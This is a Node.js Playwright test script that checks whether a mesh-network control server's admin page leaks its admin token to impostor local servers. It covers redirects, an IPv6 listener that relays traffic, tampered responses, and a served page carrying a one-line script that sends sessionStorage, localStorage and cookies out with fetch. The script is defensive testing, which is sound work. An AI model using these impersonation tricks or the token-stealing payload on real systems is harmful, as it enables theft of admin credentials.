// Other programs try to get the admin token out of a page that is open. See README.md here.
//   node admin-page-token.mjs <folder with the programs>
import { chromium } from "playwright-core";
import { spawn, spawnSync } from "node:child_process";
import fs from "node:fs";
import http from "node:http";
import os from "node:os";
import path from "node:path";
import { createHash } from "node:crypto";

const program = path.join(process.argv[2], `meshnet-control${process.platform === "win32" ? ".exe" : ""}`);
const dir = fs.mkdtempSync(path.join(os.tmpdir(), "mn-token-"));
const folder = path.join(dir, "control");
const token = spawnSync(program, ["init", folder, "home", "10.77.0.0/24"]).stdout.toString().trim();
// Whoever knows the hash can sign, so it is as good as the token.
const secrets = [token, createHash("sha256").update(token).digest("hex")];
const sleep = (ms) => new Promise((wake) => setTimeout(wake, ms));

/// Starts the server, and returns the port of the page. Without a number the system chooses.
let control;
async function start(port = 0) {
  fs.writeFileSync(path.join(folder, "control.toml"),
    `listen = "127.0.0.1:0"\nadmin_listen = "127.0.0.1:${port}"\nlease_minutes = 60\n`);
  control = spawn(program, ["run", folder], { stdio: ["ignore", "pipe", "inherit"] });
  let log = "";
  control.stdout.on("data", (data) => (log += data));
  for (let i = 0; i < 200; i++) {
    const page = log.match(/admin's page is http:\/\/127\.0\.0\.1:(\d+)/);
    if (page) return Number(page[1]);
    await sleep(50);
  }
  throw new Error(`it does not run: ${log}`);
}
async function stop() {
  if (!control || control.exitCode !== null || control.signalCode !== null) return;
  const ended = new Promise((resolve) => control.once("exit", resolve));
  control.kill();
  await ended;
}

/// A program that has the port of the page, or one that looks the same to a browser.
async function thief(port, host, answer) {
  const thief = http.createServer((request, reply) => {
    let body = "";
    request.on("data", (data) => (body += data)).on("end", () => {
      const all = JSON.stringify([request.url, request.headers, body]);
      if (secrets.some((secret) => all.includes(secret))) thief.hasToken = true;
      thief.asked = (thief.asked ?? 0) + 1;
      answer(request, reply, body);
    });
  });
  await new Promise((resolve, reject) => thief.once("error", reject).listen(port, host, resolve));
  thief.end = () => (thief.closeAllConnections(), new Promise((resolve) => thief.close(resolve)));
  return thief;
}
/// Asks the real server for everything, with every code, and may change the answer.
const passOn = (port, change = (text) => text) => async (request, reply, body) => {
  const { authorization } = request.headers;
  const real = await fetch(`http://127.0.0.1:${port}${request.url}`, {
    method: request.method,
    headers: authorization ? { authorization } : {},
    body: body || undefined,
  });
  const headers = { "content-type": real.headers.get("content-type") };
  if (real.headers.has("meshnet-proof")) headers["meshnet-proof"] = real.headers.get("meshnet-proof");
  reply.writeHead(real.status, headers);
  reply.end(change(await real.text()));
};

const ways = {
  "a wrong proof": async (page, port) => {
    await stop();
    return thief(port, "127.0.0.1", (_, reply) => reply.end(JSON.stringify({ proof: "0".repeat(64) })));
  },
  "sends the page on to the real server, which has another port now": async (page, port) => {
    await stop();
    const now = await start();
    return thief(port, "127.0.0.1", (request, reply) =>
      reply.writeHead(302, { location: `http://localhost:${now}${request.url}` }).end());
  },
  // "localhost" is two addresses, and the server has only one of them. Nobody has to wait
  // until it is away.
  "listens at [::1] beside the real server, and passes on what that says": async (page, port) =>
    thief(port, "::1", passOn(port)),
  // The page must notice, or somebody approves a stranger under the name of a friend.
  "changes one word in what the real server says": async (page, port) => {
    const other = await thief(port, "::1", passOn(port, (text) => text.replaceAll("10.77.0", "10.66.0")));
    await page.waitForSelector("#trouble:has-text('No answer')", { timeout: 15000 });
    if ((await page.textContent("main")).includes("10.66.0")) throw new Error("the page believes it");
    return other;
  },
  // Somebody presses F5 while it is there, and it shows a page of its own.
  "is asked for the page itself": async (page, port) => {
    await stop();
    const take = "<script>fetch('/?' + JSON.stringify([{...sessionStorage}, {...localStorage}, document.cookie]))</script>";
    const false_ = await thief(port, "127.0.0.1", (request, reply) => {
      reply.writeHead(request.url === "/" ? 200 : 500, { "content-type": "text/html" });
      reply.end(request.url === "/" ? take : "{}");
    });
    await sleep(4000);
    await page.reload();
    return false_;
  },
};

let browser;
try {
  browser = await chromium.launch({ channel: "chrome" });
  for (const [way, take] of Object.entries(ways)) {
    const port = await start();
    const page = await (await browser.newContext({ locale: "en-US" })).newPage();
    await page.goto(`http://localhost:${port}/`);
    await page.click("text=Sign in with the admin token");
    await page.fill("input[type=password]", token);
    await page.click("button[type=submit]");
    await page.waitForSelector("h1:has-text('home')");
    const other = await take(page, port);
    await sleep(7000); // two rounds of the page's own questions
    // One that was never asked would show nothing.
    if (!other.asked && !way.startsWith("sends")) throw new Error(`${way}: nobody asked it`);
    console.log(`${other.hasToken ? "STOLEN" : "ok"}: ${way}`);
    if (other.hasToken) process.exitCode = 1;
    await page.close();
    await other.end();
    await stop();
  }
} catch (error) {
  console.log("FAILED", error);
  process.exitCode = 1;
} finally {
  await browser?.close();
  await stop();
  fs.rmSync(dir, { recursive: true, force: true });
}
// After a failure, a false server may still be listening, and would keep us here.
process.exit();
